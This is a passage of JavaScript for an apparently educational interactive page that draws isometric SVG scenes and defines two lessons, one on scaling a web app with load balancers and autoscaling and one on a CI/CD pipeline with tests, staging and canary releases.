  return g+'</g>';
}
function fpoly(x,y,w,d,z,dx,dy){return pts([P(x,y,z),P(x+w,y,z),P(x+w,y+d,z),P(x,y+d,z)].map(function(p){return [p[0]+dx,p[1]+dy]}))}
/* a 3D box: x,y,z = back corner on the floor grid, w,d,h = size. Gradient faces, soft shadow, lit edges */
function ibox(x,y,z,w,d,h,pal,o){
  o=o||{};
  var c=typeof pal==='string'?PAL[pal]:pal,st=o.stroke||ISOK.edge,sw=o.sw||1;
  var t=[P(x,y,z+h),P(x+w,y,z+h),P(x+w,y+d,z+h),P(x,y+d,z+h)];
  var l=[P(x,y+d,z),P(x+w,y+d,z),P(x+w,y+d,z+h),P(x,y+d,z+h)];
  var r=[P(x+w,y,z),P(x+w,y+d,z),P(x+w,y+d,z+h),P(x+w,y,z+h)];
  var K=ISOK.clay?.3:1,gl=lg(mixc(c[1],.12*(ISOK.clay?.5:1)),mixc(c[1],-.32*K),0,0,0,1),gr=lg(mixc(c[2],.1*(ISOK.clay?.5:1)),mixc(c[2],-.38*K),0,0,0,1),gt=lg(mixc(c[0],.16*(ISOK.clay?.4:1)),mixc(c[0],-.08*K),0,0,1,1);
  var sh=(o.noshadow||h<5)?'':'<polygon points="'+fpoly(x,y,w,d,z,h*0.45,h*0.18)+'" fill="'+ISOK.shc+'" opacity="'+ISOK.sho+'" filter="url(#bl3)"/>';
  var hi='<path d="M'+t[3][0].toFixed(1)+','+t[3][1].toFixed(1)+' L'+t[2][0].toFixed(1)+','+t[2][1].toFixed(1)+' L'+t[1][0].toFixed(1)+','+t[1][1].toFixed(1)+'" fill="none" stroke="#fff" stroke-opacity="'+ISOK.hi+'" stroke-width="1.1" stroke-linecap="round" stroke-linejoin="round"/>';
  var vh='<path d="M'+l[1][0].toFixed(1)+','+l[1][1].toFixed(1)+' L'+l[2][0].toFixed(1)+','+l[2][1].toFixed(1)+'" stroke="#fff" stroke-opacity=".22" stroke-width="1"/>';
  return sh+'<g'+(o.op?' opacity="'+(ISOK.clay?Math.max(o.op,.94):o.op)+'"':'')+(o.glow?' style="filter:drop-shadow('+ISOK.gs+o.glow+')"':'')+'>'+gl[0]+gr[0]+gt[0]+poly(l,o.round?c[1]:gl[1],o.round?c[1]:st,o.round?o.rw:sw)+poly(r,o.round?c[2]:gr[1],o.round?c[2]:st,o.round?o.rw:sw)+poly(t,o.round?c[0]:gt[1],o.round?c[0]:st,o.round?o.rw:sw)+hi+vh+'</g>';
}
/* flat slab with a glowing rim: the "platform" every object stands on */
function plat(x,y,w,d,tone,dashed){
  if(ISOK.clay){var ac=tone&&tone!=='idle',cc={ok:'#ff8a1f',run:'#3f8fd0',bad:'#e5545f',wait:'#d9a21b'}[tone||'idle'];
    var sh='<polygon points="'+fpoly(x,y,w,d,0,7,10)+'" fill="#3a4658" opacity=".24" filter="url(#bl7)"/>',a=P(x,y+d,1.2),b=P(x+w,y+d,1.2),c=P(x+w,y,1.2),dp='M'+a[0].toFixed(1)+','+a[1].toFixed(1)+' L'+b[0].toFixed(1)+','+b[1].toFixed(1)+' L'+c[0].toFixed(1)+','+c[1].toFixed(1);
    return sh+ibox(x+.13,y+.13,3,w-.26,d-.26,2,'metal',{round:1,rw:6,noshadow:true})+(ac?'<path d="'+dp+'" fill="none" stroke="'+cc+'" stroke-width="6" opacity=".4" filter="url(#bl3)" class="gp2"/>':'')+'<path d="'+dp+'" fill="none" stroke="'+(ac?cc:'#d5dae0')+'" stroke-width="2.2" stroke-linecap="round"'+(dashed?' stroke-dasharray="6 5"':'')+'/>';}
  var col={ok:'#ff8a1f',run:'#3f8fd0',bad:'#ff5f6d',idle:ISOK.idle,wait:'#f2c744'}[tone||'idle'];
  var t=[P(x,y,5),P(x+w,y,5),P(x+w,y+d,5),P(x,y+d,5)],act=tone&&tone!=='idle',i,gl='';
  if(act)gl='<polygon points="'+fpoly(x-.15,y-.15,w+.3,d+.3,0,0,4)+'" fill="'+col+'" opacity="'+ISOK.pg+'" filter="url(#bl7)"/>';
  for(i=1;i<3;i++){var a=P(x+w*i/3,y,5),b=P(x+w*i/3,y+d,5),c=P(x,y+d*i/3,5),e=P(x+w,y+d*i/3,5);
    gl+='<path d="M'+a[0].toFixed(1)+','+a[1].toFixed(1)+' L'+b[0].toFixed(1)+','+b[1].toFixed(1)+' M'+c[0].toFixed(1)+','+c[1].toFixed(1)+' L'+e[0].toFixed(1)+','+e[1].toFixed(1)+'" stroke="'+col+'" stroke-opacity=".16" stroke-width=".8" fill="none"/>'}
  return gl+ibox(x,y,0,w,d,5,'slab',{stroke:col,sw:1.4,glow:act?col:null,noshadow:true})+
    '<polygon points="'+pts(t)+'" fill="'+col+'" fill-opacity=".05" stroke="'+col+'" stroke-width="1.1" stroke-opacity=".6"'+(dashed?' stroke-dasharray="5 4"':'')+'/>'+
    [0,1,2,3].map(function(k){var p=t[k],q=t[(k+1)%4],u=t[(k+3)%4],m=function(a,b){return [a[0]+(b[0]-a[0])*.16,a[1]+(b[1]-a[1])*.16]},A=m(p,q),B=m(p,u);return '<path d="M'+A[0].toFixed(1)+','+A[1].toFixed(1)+' L'+p[0].toFixed(1)+','+p[1].toFixed(1)+' L'+B[0].toFixed(1)+','+B[1].toFixed(1)+'" fill="none" stroke="'+col+'" stroke-width="1.8" stroke-linecap="round" stroke-opacity="'+(act?.95:.45)+'"/>'}).join('');
}
/* a floor ring, used for security groups and VPC edges */
function ring(x,y,w,d,col,dash,z){
  z=z||5.5;
  return '<polygon points="'+pts([P(x,y,z),P(x+w,y,z),P(x+w,y+d,z),P(x,y+d,z)])+'" fill="'+(col||'#3f8fd0')+'" fill-opacity=".07" stroke="'+(col||'#3f8fd0')+'" stroke-width="1.6" stroke-dasharray="'+(dash||'6 5')+'"/>';
}
function ledDot(x,y,z,cls,blink,k){
  var p=P(x,y,z);
  return '<circle cx="'+p[0].toFixed(1)+'" cy="'+p[1].toFixed(1)+'" r="2.1" class="'+cls+'">'+(blink&&!reduce?'<animate attributeName="opacity" values="1;.25;1" dur="1.4s" begin="-'+((k||0)*0.4)+'s" repeatCount="indefinite"/>':'')+'</circle>';
}
/* server rack: a metal tower with slots and status lights on its right face */
function rack(x,y,tone,o){
  o=o||{};
  var h=o.h||34,pal=tone==='dead'?'grey':'metal',g=ibox(x,y,5,1.4,1.4,h,pal,{glow:o.glow});
  var led=tone==='dead'?'c-bad':(tone==='hot'?'c-bad':(tone==='warm'?'c-slow':'c-res')),k;
  var top=P(x+.7,y+.7,5+h+0);g+='<ellipse cx="'+top[0].toFixed(1)+'" cy="'+top[1].toFixed(1)+'" rx="7" ry="3" fill="#fff" opacity=".16"/>';
  for(k=0;k<3;k++){
    var z=8+k*10,a=P(x+1.4,y+0.2,z),b=P(x+1.4,y+1.2,z),c=P(x+1.4,y+1.2,z+6),d=P(x+1.4,y+0.2,z+6);
    g+=poly([a,b,c,d],ISOK.slot,'rgba(3,12,18,.5)',.8);
    g+=ledDot(x+1.4,y+0.45,z+3,led,tone!=='dead',k);
  }
  return g;
}
/* flat icon standing upright above a floor point */
function bill(name,x,y,z,size,o){var p=P(x,y,z);return ic(name,p[0]-size/2,p[1]-size,size,o)}
/* glass info card, like the labels in the reference */
function card(cx,cy,title,lines,tone,w){
  w=w||110;var col={ok:'#ff8a1f',bad:'#ff5f6d',run:'#3f8fd0',wait:'#f2c744',idle:'#ff8a1f'}[tone||'idle'],h=22+(lines?lines.length*14:0),x=cx-w/2,y=cy-h/2;
  var s='<rect x="'+x+'" y="'+y+'" width="'+w+'" height="'+h+'" rx="6" fill="'+ISOK.card+'" stroke="'+col+'" stroke-opacity=".7" stroke-width="1"/>';
  s+='<rect x="'+(x+8)+'" y="'+(y+8.5)+'" width="6" height="6" fill="'+col+'"/>'+T(x+19,y+16,title,'lbl xs');
  (lines||[]).forEach(function(l,i){s+=T(x+8,y+31+i*14,l,'lbl sm')});
  return s;
}
function leader(x1,y1,x2,y2,col){return '<path d="M'+x1+','+y1+' L'+x2+','+y2+'" stroke="'+(col||'#ff8a1f')+'" stroke-opacity=".45" stroke-width="1" stroke-dasharray="3 3" fill="none"/>'}
/* glowing pipe along floor points; returns path data too, so packets can follow it */
function pipeD(a,z){return 'M'+a.map(function(q){var p=P(q[0],q[1],z==null?3:z);return p[0].toFixed(1)+','+p[1].toFixed(1)}).join(' L')}
function pipe(a,state,z){
  var d=pipeD(a,z),dead=state==='dead';
  return '<path d="'+d+'" fill="none" stroke="'+(dead?'#ff5f6d':'#ff8a1f')+'" stroke-opacity="'+(dead?.25:.22)+'" stroke-width="8" stroke-linecap="round" stroke-linejoin="round"/>'+
    '<path d="'+d+'" class="ln'+(dead?' dead':(state==='flow'?' flow':''))+'" style="stroke-width:2.2"/>';
}
/* depth-sorted drawing queue: draw things in front last */
function Qnew(){return []}
function Qadd(q,x,y,s){q.push({d:x+y,s:s})}
function Qflush(q){q.sort(function(a,b){return a.d-b.d});return q.map(function(o){return pop(o.s)}).join('')}
function xmark(x,y,z){var p=P(x,y,z);return '<path d="M'+(p[0]-8)+','+(p[1]-8)+' l16,16 m0,-16 l-16,16" class="cross"/>'}
function G(sx,sy){var a=(sy-IOY)/IH,b=(sx-IOX)/IW;return [(a+b)/2,(a-b)/2]}
function cyl(sx,sy,r,h,pal,glow){
  var c=PAL[pal],rx=r,ry=r*0.5,st='rgba(3,12,18,.85)',id='g'+(++GID);
  var gd='<linearGradient id="'+id+'" x1="0" y1="0" x2="1" y2="0"><stop offset="0" stop-color="'+mixc(c[1],-.35)+'"/><stop offset=".35" stop-color="'+mixc(c[1],.22)+'"/><stop offset="1" stop-color="'+mixc(c[1],-.4)+'"/></linearGradient>';
  return '<ellipse cx="'+(sx+h*0.3)+'" cy="'+(sy+3)+'" rx="'+(rx*1.05)+'" ry="'+(ry*1.05)+'" fill="'+ISOK.shc+'" opacity="'+(ISOK.sho-.02)+'" filter="url(#bl3)"/><g'+(glow?' style="filter:drop-shadow(0 0 8px '+glow+')"':'')+'>'+gd+'<path d="M'+(sx-rx)+','+sy+' L'+(sx-rx)+','+(sy-h)+' A'+rx+','+ry+' 0 0 0 '+(sx+rx)+','+(sy-h)+' L'+(sx+rx)+','+sy+' A'+rx+','+ry+' 0 0 1 '+(sx-rx)+','+sy+'Z" fill="url(#'+id+')" stroke="'+st+'"/><ellipse cx="'+sx+'" cy="'+(sy-h)+'" rx="'+rx+'" ry="'+ry+'" fill="'+mixc(c[0],.08)+'" stroke="'+st+'"/><ellipse cx="'+sx+'" cy="'+(sy-h)+'" rx="'+(rx*.7)+'" ry="'+(ry*.7)+'" fill="none" stroke="#fff" stroke-opacity=".35"/></g>';
}

function drawScale(s){
  IOY=84-Math.max(0,s.servers-3)*8;
  var m=scaleModel(s),n=s.servers,lb=n>1,q=Qnew(),o='',i,share=m.load/m.healthy,np=clamp(Math.ceil(s.users/300),1,9),paths=[];
  for(i=0;i<n;i++){
    var yc=i*2.1+0.95,down=m.failed&&i===n-1;
    var a=lb?[[3.4,6.7],[5.2,6.7],[5.2,4.1],[7.9,4.1],[7.9,yc],[8.6,yc]]:[[3.4,6.7],[7.9,6.7],[7.9,yc],[8.6,yc]];
    paths.push({a:a,down:down});o+=pipe(a,down?'dead':null);
  }
  for(i=0;i<n;i++){
    var pa=paths[i];if(pa.down)continue;
    var ui=share/60,k=clamp(Math.round(share/18),1,3),cls=ui>0.8?'c-slow':'c-req',d=2.6,fw=pipeD(pa.a),bw=pipeD(pa.a.slice().reverse());
    for(var j=0;j<k;j++)o+=packet(fw,d,(j*d/k)+i*0.15,cls);
    if(ui<1)o+=packet(bw,d,1.3+i*0.15,'c-res');
  }
  var ug='',ps;
  for(i=0;i<np;i++){var pp=P(0.5+(i%3)*1.1,5.4+Math.floor(i/3)*1.1,5);ug+='<g>'+(reduce?'':'<animateTransform attributeName="transform" type="translate" values="0 0;0 -3;0 0" dur="1.8s" begin="-'+(i*0.3).toFixed(1)+'s" repeatCount="indefinite"/>')+ic('user',pp[0]-15,pp[1]-30,30,{k:i%3})+'</g>'}
  Qadd(q,0,5,plat(0,5,3.4,3.4,'idle')+ug);
  ps=P(1.7,9.7,0);o+=chip(ps[0],ps[1]+2,fmt(s.users)+' users');
  if(lb){
    var lp=P(4.6,5.0,0);
    Qadd(q,4.4,3.3,plat(4.4,3.3,1.6,1.6,'run')+ibox(4.65,3.55,5,1.1,1.1,16,'blue',{glow:'rgba(63,143,208,.6)'})+bill('lb',5.2,4.1,22,40)+'<g class="fl">'+vpanel(4.2,3.4,52,2.0,34,'x','dash')+'</g>');
    o+=T(lp[0],lp[1]+18,'load balancer','lbl xs','middle')+chip(lp[0]-150,lp[1]+110,'round robin');
    if(m.failed)o+=chip(lp[0]-150,lp[1]+146,'skipping server '+n,'c-bad');
  }
  for(i=0;i<n;i++){
    var y=i*2.1,down2=paths[i].down,u2=down2?0:share/60,over=u2>=1,tone=down2?'dead':(over?'hot':(u2>=0.7?'warm':'ok'));
    var g=plat(8.2,y,1.9,1.9,down2||over?'bad':(u2>=0.7?'wait':'ok'),down2)+rack(8.5,y+0.25,tone);
    if(over&&!reduce)g='<g><animateTransform attributeName="transform" type="translate" values="0 0;-2 0;2 0;0 0" dur=".4s" repeatCount="indefinite"/>'+g+'</g>';
    var lp2=P(10.7,y+1.0,0);
    g+=T(lp2[0]+2,lp2[1]+4,down2?'S'+(i+1)+' down':'S'+(i+1)+' · '+Math.round(Math.min(u2,1)*100)+'%','lbl xs');
    if(down2)g+=xmark(9.15,y+1,36);
    if(over)for(var z=0;z<3;z++){var qp=P(8.5+0.7,y+0.95,46);g+='<rect x="'+(qp[0]-9+z*8)+'" y="'+(qp[1]-14)+'" width="6" height="9" rx="2" class="pk c-queue">'+(reduce?'':'<animate attributeName="y" values="'+(qp[1]-14)+';'+(qp[1]-21)+';'+(qp[1]-14)+'" dur=".6s" begin="'+(z*0.15)+'s" repeatCount="indefinite"/>')+'</rect>'}
    Qadd(q,8.2,y,g);
  }
  o+=Qflush(q);
  o+=chip(330,24,m.u>=1?'requests timing out':'≈ '+m.p50+' round trip',m.u>=1?'c-bad':null);
  return o;
}
LESSONS.push({
  id:'scaling',icon:'lb',parts:[["user", {}, "Users", "People or apps sending requests."], ["lb", {}, "Load balancer", "Splits traffic across servers."], ["server", {}, "Server", "Runs your app. The light shows how busy it is."], ["clock", {}, "Latency", "How long one request takes."]],name:'Scaling a web app',
  blurb:'Watch load grow on one server, then add a load balancer, lose a server and let autoscaling react. Capacity is 60 requests per second per server and every user sends about one request every 20 seconds.',
  legend:[['c-req','request'],['c-res','response'],['c-slow','slow request'],['c-queue','waiting in queue'],['c-bad','server down']],
  draw:drawScale,metrics:scaleMetrics,
  steps:[
   {label:'One server',tag:'SETUP',title:'One server, a few users',
    text:'200 users send about 10 requests per second. One app server can finish around 60 per second, so it is mostly idle and answers in about 140 ms. Watch the blue requests go in and the green responses come back.',
    idea:'Capacity is how many requests per second a server can finish. Utilization is load divided by capacity.',scene:{users:200,servers:1}},
   {label:'Busier',tag:'LOAD',title:'Latency climbs before anything breaks',
    text:'At 1,000 users the load is 50 requests per second, 83% of capacity. Nothing has failed, but requests now wait behind each other. P50 latency is several times higher and P99, the slowest 1% of requests, is much worse.',
    idea:'Queues grow non-linearly. The last 20% of utilization costs far more latency than the first 80%.',scene:{users:1000,servers:1}},
   {label:'Overload',tag:'FAIL',title:'Past 100%, requests wait and then fail',
    text:'At 2,000 users, requests arrive faster than the server can finish them. A queue builds, requests time out, and throughput is stuck at the server ceiling of 60 requests per second no matter how many users arrive.',
    idea:'Extra load beyond capacity is not served. It waits, then it fails.',scene:{users:2000,servers:1}},
   {label:'Scale out',tag:'SCALE',title:'Scale out behind a load balancer',
    text:'Add two more servers and put a load balancer in front. It spreads requests round robin, so each server sees a third of the traffic and latency drops back to normal.',
    idea:'Horizontal scaling adds machines. Vertical scaling makes one machine bigger. Horizontal also removes the single point of failure.',scene:{users:2000,servers:3}},
   {label:'Failure',tag:'FAIL',title:'One server dies and nobody notices',
    text:'Health checks see that server 3 stopped answering and the load balancer stops sending it traffic. Users see no errors, but the two remaining servers now run hotter at 83%.',
    idea:'Plan for N+1: keep enough spare capacity that losing one server does not push the rest past their limit.',scene:{users:2000,servers:3,failed:true}},
   {label:'Autoscale',tag:'SCALE',title:'Autoscaling adds capacity for you',
    text:'Traffic doubles to 4,000 users. An autoscaler watches utilization and adds servers until it falls back under a target, often 60 to 70%. When traffic drops it removes them again to save money.',
    idea:'Scale on a metric such as CPU, requests per second or queue depth, not on a schedule you have to guess.',scene:{users:4000,servers:5}},
   {label:'Try it',tag:'PLAY',title:'Break it yourself',pg:true,
    text:'Drag the users slider up, add or remove servers, and kill one. Find the point where utilization crosses 100% and see how many servers you need to bring latency back under control.',
    idea:'Try 3,000 users with 3 servers, then kill one. Then add a fourth.'}
  ],
  pg:{
   init:function(){return {users:1500,servers:2,failed:false}},
   scene:function(p){return p},
   fmt:{users:function(v){return fmt(v)}},
   controls:function(p){return '<label class="ctl"><span>Users <b id="v-users">'+fmt(p.users)+'</b></span><input type="range" id="c-users" data-k="users" min="100" max="6000" step="100" value="'+p.users+'"></label>'+
    '<label class="ctl"><span>Servers <b id="v-servers">'+p.servers+'</b></span><input type="range" id="c-servers" data-k="servers" min="1" max="6" step="1" value="'+p.servers+'"></label>'+
    '<label class="ctl chk"><input type="checkbox" id="c-failed" data-k="failed"'+(p.failed?' checked':'')+'> Kill one server</label><p class="msg" id="pgmsg">Killing a server needs at least 2 servers.</p>'},
   set:function(p,k,v){p[k]=v},
   act:function(){}
  }
});

/* =========================================================
   LESSON 2: CI/CD pipeline
   ========================================================= */
var STG=['Commit','Build','Test','Package','Staging','Prod'], DUR=['2s','9s','24s','31s','18s',''];
function ci(st,at,tag,log,m,split){return {st:st,at:at,tag:tag,log:log,m:m,split:split==null?null:split}}
function mt(stage,lead,tests,ts,rel,rs,ss){return [['Stage',stage,ss||'ok'],['Lead time',lead,'ok'],['Tests',tests,ts||'ok'],['Release',rel,rs||'ok']]}
var STG_IC=['commit','gear','flask','pkg','window','rocket'];
var STG_IC=['commit','gear','flask','pkg','window','rocket'];
var STG_IC=['commit','gear','flask','pkg','window','rocket'];
var STG_IC=['commit','gear','flask','pkg','window','rocket'];
var STG_IC=['commit','gear','flask','pkg','window','rocket'];
var STG_IC=['commit','gear','flask','pkg','window','rocket'];
function drawCI(s){
  IOY=56;
  var q=Qnew(),o='',i,Y=2.4,X=function(k){return 0.2+k*2.5},tc={pass:'ok',run:'run',fail:'bad'};
  for(i=0;i<5;i++){
    var a=[[X(i)+0.9,Y+0.9],[X(i+1)+0.9,Y+0.9]];
    o+=pipe(a,s.st[i+1]==='run'?'flow':null);
    if(s.st[i]==='pass'&&s.st[i+1]==='run')o+=packet(pipeD(a),1.1,0,'c-req');
  }
  var tagX=0;
  for(i=0;i<6;i++){
    var st=s.st[i],x=X(i),cp=P(x+0.9,Y+0.9,8),g=plat(x,Y,1.8,1.8,tc[st]||'idle');
    g+=ibox(x+0.45,Y+0.45,5,0.9,0.9,4,'dark');
    if(st==='run'&&!reduce)g+='<polygon points="'+pts([P(x-0.2,Y-0.2,5.5),P(x+2,Y-0.2,5.5),P(x+2,Y+2,5.5),P(x-0.2,Y+2,5.5)])+'" fill="none" stroke="#3f8fd0" stroke-width="2.4"><animate attributeName="opacity" values=".9;.1;.9" dur="1.2s" repeatCount="indefinite"/></polygon>';
    g+=ic(STG_IC[i],cp[0]-20,cp[1]-44,40,{run:st==='run',spin:st==='run',dim:!tc[st]});
    var bx=cp[0]+22,by=cp[1]-46;
    if(st==='pass')g+='<circle cx="'+bx+'" cy="'+by+'" r="9" class="pk c-res"/><path d="M'+(bx-4)+','+by+' l3,3.5 l5.5,-6.5" fill="none" stroke="#2a1400" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round"'+(i===s.at&&!reduce?' stroke-dasharray="14" stroke-dashoffset="14"><animate attributeName="stroke-dashoffset" from="14" to="0" dur=".45s" begin=".25s" fill="freeze"/></path>':'/>');
    else if(st==='fail')g+='<circle cx="'+bx+'" cy="'+by+'" r="9" class="pk c-bad"/><path d="M'+(bx-3.5)+','+(by-3.5)+' l7,7 m0,-7 l-7,7" fill="none" stroke="#2a1400" stroke-width="2.4" stroke-linecap="round"/>';
    var lp=P(x+0.9,Y+1.8,0);
    g+=T(lp[0],lp[1]+16,STG[i],'lbl xs','middle');
    if(st==='pass')g+=T(lp[0],lp[1]+30,DUR[i],'lbl sm','middle');
    Qadd(q,x,Y,g);
    if(i===s.at)tagX=cp[0];
  }
  o+=Qflush(q);
  var tw=Math.round(s.tag.length*8+26),tcx=clamp(tagX,tw/2+8,640-tw/2-10);
  o+=leader(tagX,32,tagX,P(X(s.at)+0.9,Y+0.9,8)[1]-48)+chip(tcx,22,s.tag);
  if(s.split!=null){
    var sw2=Math.max(6,Math.round(150*s.split/100));
    o+='<rect x="448" y="310" width="176" height="56" rx="6" fill="rgba(6,14,21,.9)" stroke="#ff8a1f" stroke-opacity=".55"/><rect x="456" y="318" width="6" height="6" fill="#ff8a1f"/>'+T(468,325,'canary release','lbl xs')+'<rect x="460" y="334" width="150" height="9" rx="4.5" class="track"/><rect x="460" y="334" width="'+sw2+'" height="9" rx="4.5" class="pk c-req">'+(still?'':'<animate attributeName="width" from="0" to="'+sw2+'" dur=".6s" fill="freeze"/>')+'</rect>'+T(460,358,'v1.8.4 gets '+s.split+'%','lbl sm');
  }
  o+='<rect x="18" y="262" width="418" height="112" rx="8" class="term"/>';
  o+='<circle cx="34" cy="276" r="4.5" fill="#ff5f57"/><circle cx="50" cy="276" r="4.5" fill="#febc2e"/><circle cx="66" cy="276" r="4.5" fill="#28c840"/>'+T(84,280,'ci runner · pipeline #483','tl dim');
  var nl=Math.min(s.log.length,5),lg=function(t){return t.length>56?t.slice(0,55)+'…':t};
  for(i=0;i<nl;i++)o+=T(32,299+i*15,lg(s.log[i][1]),'tl '+(s.log[i][0]||''));
  if(nl)o+='<rect x="'+Math.round(32+lg(s.log[nl-1][1]).length*7.25+5)+'" y="'+(299+(nl-1)*15-10)+'" width="7" height="12" fill="#6ee7a8">'+(reduce?'':'<animate attributeName="opacity" values="1;0;1" dur="1s" repeatCount="indefinite"/>')+'</rect>';
  return o;
}
function ciFrames(p){
  var F=[],tag=p.broken?'a1f3c9e':'b72d04a',P='pass',R='run',I='idle',X='fail',pct=p.pct,hit=(pct*6/100).toFixed(1);
  F.push(ci([P,I,I,I,I,I],0,tag,[['','$ git push origin main'],['dim','9c2e1b0..'+tag+'  main -> main'],['','→ pipeline #483 started']],mt('Commit','0:03','—','n','v1.8.3 live'),null));
  F.push(ci([P,R,I,I,I,I],1,tag,[['','$ npm ci && npm run build'],['dim','compiling 86 modules…']],mt('Build','0:15','—','n','v1.8.3 live')));
  F.push(ci([P,P,R,I,I,I],2,tag,[['','$ npm test'],['dim','running 128 tests…']],mt('Test','0:40','…','n','v1.8.3 live')));
  if(p.broken){
    F.push(ci([P,P,X,I,I,I],2,tag,[['bad','✗ api › checkout total'],['bad','  expected 42.00, got 41.99'],['bad','127 passed, 1 failed'],['dim','pipeline stopped. nothing was released.']],mt('Test','1:05','127/128','bad','v1.8.3 live','ok','bad')));
    return F;
  }
  F.push(ci([P,P,P,I,I,I],2,tag,[['ok','✓ 128 passed, 0 failed']],mt('Test','1:05','128/128','ok','v1.8.3 live')));
  F.push(ci([P,P,P,R,I,I],3,tag,[['','$ docker build -t registry/app:1.8.4 .'],['','$ docker push registry/app:1.8.4'],['dim','pushing layers…']],mt('Package','1:30','128/128','ok','v1.8.3 live')));
  F.push(ci([P,P,P,P,R,I],4,tag,[['','$ kubectl apply -f staging/'],['dim','running smoke tests…']],mt('Staging','2:05','128/128','ok','v1.8.3 live')));
  F.push(ci([P,P,P,P,P,R],5,tag,[['','canary: '+pct+'% of traffic → v1.8.4'],['dim','watching error rate for 2 minutes…']],mt('Prod canary','2:30','128/128','ok','v1.8.3 live'),pct));
  if(p.bug){
    F.push(ci([P,P,P,P,P,X],5,tag,[['bad','✗ error rate 6.0% (limit 1.0%)'],['bad','→ auto-rollback to v1.8.3'],['dim','requests affected: '+hit+'% of all traffic']],mt('Rollback','4:40','128/128','ok','Rolled back','bad','bad'),pct));
  }else{
    F.push(ci([P,P,P,P,P,P],5,tag,[['ok','✓ error rate 0.1% (limit 1.0%)'],['ok','promoted to 100%'],['','v1.8.4 is live']],mt('Done','4:40','128/128','ok','v1.8.4 live'),100));
  }
  return F;
}
LESSONS.push({
  id:'pipeline',icon:'rocket',parts:[["commit", {}, "Commit", "A saved change that starts the pipeline."], ["gear", {}, "Build", "Turns code into something runnable."], ["flask", {}, "Test", "Automatic checks that catch bugs."], ["pkg", {}, "Package", "The artifact that gets released."], ["window", {}, "Staging", "A safe copy of production."], ["rocket", {}, "Production", "What real users see."]],name:'CI/CD pipeline',
  blurb:'Follow one change from git push to production. See where a bad change is stopped and how a canary release limits the damage of a bug the tests missed.',
  legend:[['c-ok','passed'],['c-run','running'],['c-bad','failed'],['c-idle','not reached']],
  draw:drawCI,metrics:function(s){return s.m},
  steps:[
   {label:'Commit',tag:'SETUP',title:'A push starts the pipeline',
    text:'You push commit a1f3c9e. A webhook tells the CI server, which checks out the code on a clean runner and starts the first stage. Nobody clicks anything.',
    idea:'Continuous integration means every change is built and tested automatically, on a clean machine, not only on yours.',
    scene:ci(['pass','idle','idle','idle','idle','idle'],0,'a1f3c9e',[['','$ git push origin main'],['dim','9c2e1b0..a1f3c9e  main -> main'],['','→ pipeline #483 started']],mt('Commit','0:03','—','n','v1.8.3 live'))},
   {label:'Build',tag:'BUILD',title:'Build once, reuse the result',
    text:'The runner installs dependencies and compiles the code into a build artifact. The same artifact moves through every later stage, so what you test is exactly what you ship.',
    idea:'Build once, deploy many. Rebuilding for each environment can silently produce different results.',
    scene:ci(['pass','run','idle','idle','idle','idle'],1,'a1f3c9e',[['','$ npm ci && npm run build'],['dim','added 412 packages in 9s'],['ok','✓ compiled 86 modules'],['dim','artifact: dist/ (1.4 MB)']],mt('Build','0:15','—','n','v1.8.3 live'))},
   {label:'Test',tag:'TEST',title:'Automated tests are the gate',
    text:'Unit tests, API tests and lint checks run in parallel. If everything is green the change moves on. If anything is red the pipeline stops here.',
    idea:'Fast feedback matters. A pipeline that takes an hour gets skipped, so keep the quick tests first.',
    scene:ci(['pass','pass','run','idle','idle','idle'],2,'a1f3c9e',[['','$ npm test'],['dim','unit     94 tests'],['dim','api      31 tests'],['dim','lint      3 checks'],['','running…']],mt('Test','0:40','…','n','v1.8.3 live'))},
   {label:'Failure',tag:'FAIL',title:'A failing test stops the line',
    text:'One API test fails: the checkout total is 41.99 instead of 42.00. The pipeline stops, Package, Staging and Prod never start, and users keep running v1.8.3. You see the failure in minutes, not from a customer.',
    idea:'A red pipeline is the system working. The cost of the bug is one failed run.',
    scene:ci(['pass','pass','fail','idle','idle','idle'],2,'a1f3c9e',[['bad','✗ api › checkout total'],['bad','  expected 42.00, got 41.99'],['bad','127 passed, 1 failed'],['dim','pipeline stopped. nothing was released.']],mt('Test','1:05','127/128','bad','v1.8.3 live','ok','bad'))},
   {label:'Package',tag:'PACKAGE',title:'Fix it, push, and package an image',
    text:'You fix the rounding bug and push commit b72d04a. All 128 tests pass, and the pipeline builds a container image tagged 1.8.4 and pushes it to the registry. The tag is immutable: 1.8.4 will always mean this exact image.',
    idea:'Tag images with a version or commit hash. The tag latest tells you nothing about what is running.',
    scene:ci(['pass','pass','pass','run','idle','idle'],3,'b72d04a',[['','$ docker build -t registry/app:1.8.4 .'],['','$ docker push registry/app:1.8.4'],['dim','digest: sha256:7be1…c40a']],mt('Package','1:30','128/128','ok','v1.8.3 live'))},
   {label:'Staging',tag:'DEPLOY',title:'Staging is a rehearsal',
    text:'The image is deployed to staging, an environment shaped like production but with no real users. Smoke tests call the live endpoints to check the app starts, connects to its database and answers.',
    idea:'Staging catches configuration mistakes that unit tests cannot see, such as a missing environment variable.',
    scene:ci(['pass','pass','pass','pass','run','idle'],4,'b72d04a',[['','$ kubectl apply -f staging/'],['dim','deployment "app" rolled out'],['','running smoke tests…']],mt('Staging','2:05','128/128','ok','v1.8.3 live'))},
   {label:'Canary',tag:'RELEASE',title:'Release to 10% of users first',
    text:'Production gets the new version for 10% of traffic. The pipeline watches the error rate. If it stays below the limit the release is promoted to everyone. If it rises, the pipeline rolls back automatically.',
    idea:'A canary release limits the blast radius. A bug that tests missed hurts 10% of requests for two minutes instead of everyone.',
    scene:ci(['pass','pass','pass','pass','pass','run'],5,'b72d04a',[['','canary: 10% of traffic → v1.8.4'],['dim','watching error rate for 2 minutes…'],['ok','✓ error rate 0.1% (limit 1.0%)']],mt('Prod canary','2:30','128/128','ok','v1.8.3 live'),10)},
   {label:'Try it',tag:'PLAY',title:'Run the pipeline yourself',pg:true,
    text:'Choose what goes wrong, then press Run. Break a test to see the pipeline stop. Ship a bug the tests miss and compare the damage between a 10% canary and a 100% release.',
    idea:'Try "Ship a bug" with a 10% canary, then again at 100%. Compare the requests affected.'}
  ],
  pg:{
   init:function(){return {broken:false,bug:false,pct:10,running:false,scene:ci(['idle','idle','idle','idle','idle','idle'],0,'a1f3c9e',[['dim','$ waiting for a push…']],mt('Idle','0:00','—','n','v1.8.3 live'))}},
   scene:function(p){return p.scene},
   fmt:{pct:function(v){return v+'%'}},
   controls:function(p){return '<label class="ctl chk"><input type="checkbox" id="c-broken" data-k="broken"'+(p.broken?' checked':'')+'> Break a test</label>'+
    '<label class="ctl chk"><input type="checkbox" id="c-bug" data-k="bug"'+(p.bug?' checked':'')+'> Ship a bug the tests miss</label>'+
